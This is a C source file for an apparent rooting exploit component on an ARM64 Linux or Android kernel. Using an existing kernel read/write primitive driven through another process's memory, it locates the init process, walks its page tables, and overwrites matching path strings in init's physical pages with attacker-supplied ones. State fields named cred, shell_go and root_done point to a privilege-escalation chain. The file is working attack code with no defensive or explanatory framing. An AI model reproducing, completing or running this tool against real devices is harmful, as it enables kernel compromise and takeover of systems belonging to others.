#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>

struct state {
    uint64_t cred;
    int shell_go, root_done, root_stage;
    uint64_t krw_addr, krw_len;
    int krw_op, krw_done, krw_status;
};

#define TASKS_OFF 0x550
#define PID_OFF   0x650
#define COMM_OFF  0x818
#define FS_OFF    0x830
#define TASK_SZ   0xfc0
#define TASK_MM   0x5a0
#define MM_PGD    0x48

#define PAGE_OFF  0xffffff8000000000ULL
#define MEMSTART  0x80000000ULL
#define PTE_MASK  0x0000fffffffff000ULL

static int memfd = -1;
static off_t st_off;

static int state_read(struct state *s) {
    return pread(memfd, s, sizeof(*s), st_off) == (ssize_t)sizeof(*s) ? 0 : -1;
}
static int state_write(const struct state *s) {
    return pwrite(memfd, s, sizeof(*s), st_off) == (ssize_t)sizeof(*s) ? 0 : -1;
}

static int krw_op(int op, uint64_t addr, const void *buf, size_t len) {
    if (op == 2) {
        int fw = open(KRW_DIR "/kwrite", O_WRONLY | O_TRUNC);
        if (fw < 0) return -1;
        if (write(fw, buf, len) != (ssize_t)len) { close(fw); return -1; }
        close(fw);
    }
    struct state s;
    if (state_read(&s) < 0) return -1;
    s.krw_addr = addr;
    s.krw_len = len;
    s.krw_status = -999;
    s.krw_done = 0;
    s.krw_op = 0;
    if (state_write(&s) < 0) return -1;
    __sync_synchronize();
    s.krw_op = op;
    if (state_write(&s) < 0) return -1;
    int done = 0;
    for (int i = 0; i < 40000; i++) {
        if (state_read(&s) < 0) return -1;
        if (s.krw_done) { done = 1; break; }
        usleep(200);
    }
    if (!done || s.krw_status != (int)len) return -1;
    if (op == 1) {
        int fr = open(KRW_DIR "/kread", O_RDONLY);
        if (fr < 0) return -1;
        size_t got = 0;
        while (got < len) {
            ssize_t n = read(fr, (char *)buf + got, len - got);
            if (n <= 0) break;
            got += (size_t)n;
        }
        close(fr);
        if (got != len) return -1;
    }
    return 0;
}

static int kread(uint64_t a, void *b, size_t n) { return krw_op(1, a, b, n); }
static int kwrite(uint64_t a, const void *b, size_t n) { return krw_op(2, a, b, n); }

static uint64_t u64(const unsigned char *p) {
    uint64_t v; memcpy(&v, p, 8); return v;
}
static uint32_t u32(const unsigned char *p) {
    uint32_t v; memcpy(&v, p, 4); return v;
}

static int find_init(uint64_t kth_sym, uint64_t *task_out, uint64_t *fs_out) {
    uint64_t kth = 0;
    if (kread(kth_sym, &kth, 8) < 0) return -1;
    uint64_t start = kth, task = kth;
    for (int i = 0; i < 4000; i++) {
        unsigned char page[TASK_SZ];
        if (kread(task, page, sizeof(page)) < 0) return -1;
        uint32_t pid = u32(page + PID_OFF);
        uint64_t next = u64(page + TASKS_OFF);
        if (pid == 1) {
            *task_out = task;
            *fs_out = u64(page + FS_OFF);
            return 0;
        }
        uint64_t ntask = next - TASKS_OFF;
        if (!next || ntask == start) break;
        task = ntask;
    }
    return -2;
}

static int patch_page(uint64_t va, uint64_t pa, unsigned char *page,
                      const char *old, const char *newpath, int writable) {
    size_t olen = strlen(old);
    size_t nlen = strlen(newpath) + 1;
    int hits = 0;
    for (size_t off = 0; off + olen <= 4096; off++) {
        if (memcmp(page + off, old, olen) != 0) continue;
        uint64_t page_lin = PAGE_OFF + (pa - MEMSTART);
        printf("MATCH %c va=%llx pa=%llx off=%#zx old=%s\n",
               writable ? 'W' : 'R',
               (unsigned long long)(va + off),
               (unsigned long long)(pa + off), off, old);
        if (nlen <= olen) {
            if (kwrite(page_lin + off, newpath, nlen) == 0) {
                printf("PATCHED va=%llx -> %s\n",
                       (unsigned long long)(va + off), newpath);
                hits++;
            } else {
                printf("PATCH FAILED va=%llx\n",
                       (unsigned long long)(va + off));
            }
        } else {
            printf("SKIP: new path longer than old\n");
        }
    }
    return hits;
}

int main(int argc, char **argv) {
    if (argc < 7) {
        fprintf(stderr, "usage: %s ENGINE_PID BASE IDX KTHREADD_SYM OLD NEW [PO [MS]]\n", argv[0]);
        return 2;
    }
    int epid = atoi(argv[1]);
    uint64_t base = strtoull(argv[2], NULL, 0);
    int idx = atoi(argv[3]);
    uint64_t kth_sym = strtoull(argv[4], NULL, 0);
    const char *old = argv[5];
    const char *newpath = argv[6];

    char path[64];
    snprintf(path, sizeof(path), "/proc/%d/mem", epid);
    memfd = open(path, O_RDWR);
    if (memfd < 0) { perror("open mem"); return 3; }
    st_off = (off_t)base + (off_t)idx * (off_t)sizeof(struct state);

    uint64_t task = 0, fs = 0;
    if (find_init(kth_sym, &task, &fs) < 0) {
        fprintf(stderr, "init task not found\n");
        return 4;
    }
    uint64_t mm = 0, pgd = 0;
    if (kread(task + TASK_MM, &mm, 8) < 0) {
        fprintf(stderr, "read mm failed\n");
        return 4;
    }
    if (kread(mm + MM_PGD, &pgd, 8) < 0) {
        fprintf(stderr, "read pgd failed\n");
        return 4;
    }
    printf("init task=%llx fs=%llx mm=%llx pgd=%llx\n",
           (unsigned long long)task, (unsigned long long)fs,
           (unsigned long long)mm, (unsigned long long)pgd);

    if ((pgd & 0xfff) || pgd < 0xffffff8000000000ULL || pgd >= 0xffffffc000000000ULL) {
        fprintf(stderr, "refusing suspicious pgd=%llx\n", (unsigned long long)pgd);
        return 5;
    }

    unsigned char *pgdbuf = malloc(4096);
    unsigned char *pmdbuf = malloc(4096);
    unsigned char *ptebuf = malloc(4096);
    unsigned char *databuf = malloc(4096);
    if (!pgdbuf || !pmdbuf || !ptebuf || !databuf) return 6;

    if (kread(pgd, pgdbuf, 4096) < 0) {
        fprintf(stderr, "pgd read failed\n");
        return 6;
    }

    int total_hits = 0, page_tables = 0, blocks = 0;
    long present_pages = 0, writable_pages = 0;
    for (int i = 0; i < 512; i++) {
        uint64_t e = u64(pgdbuf + i * 8);
        if (!(e & 1)) continue;
        if ((e & 3) == 1) { blocks++; continue; }
        if ((e & 3) != 3) continue;
        uint64_t pa = e & PTE_MASK;
        if (pa < MEMSTART || pa > 0x400000000ULL) continue;
        uint64_t pmd_va = PAGE_OFF + (pa - MEMSTART);
        if (kread(pmd_va, pmdbuf, 4096) < 0) continue;
        page_tables++;
        for (int j = 0; j < 512; j++) {
            uint64_t p = u64(pmdbuf + j * 8);
            if (!(p & 1)) continue;
            if ((p & 3) == 1) { blocks++; continue; }
            if ((p & 3) != 3) continue;
            uint64_t p2 = p & PTE_MASK;
            if (p2 < MEMSTART || p2 > 0x400000000ULL) continue;
            uint64_t pte_va = PAGE_OFF + (p2 - MEMSTART);
            if (kread(pte_va, ptebuf, 4096) < 0) continue;
            for (int k = 0; k < 512; k++) {
                uint64_t q = u64(ptebuf + k * 8);
                if (!(q & 1)) continue;
                if ((q & 3) != 3) continue;
                uint64_t qpa = q & PTE_MASK;
                if (qpa < MEMSTART || qpa > 0x400000000ULL) continue;
                present_pages++;
                /* user-accessible and writable: AP[1]=1, and either
                 * AP[2]=0 or hardware dirty-bit management is enabled. */
                int writable = (q & (1ULL << 6)) &&
                               (!(q & (1ULL << 7)) || (q & (1ULL << 51)));
                if (writable) writable_pages++;
                uint64_t data_va = PAGE_OFF + (qpa - MEMSTART);
                if (kread(data_va, databuf, 4096) < 0) continue;
                uint64_t uva = ((uint64_t)i << 30) | ((uint64_t)j << 21) | ((uint64_t)k << 12);
                total_hits += patch_page(uva, qpa, databuf, old, newpath, writable);
            }
        }
    }
    printf("SUMMARY hits=%d pgd_tables=%d blocks_skipped=%d present=%ld writable=%ld\n",
           total_hits, page_tables, blocks, present_pages, writable_pages);
    return total_hits > 0 ? 0 : 7;
}
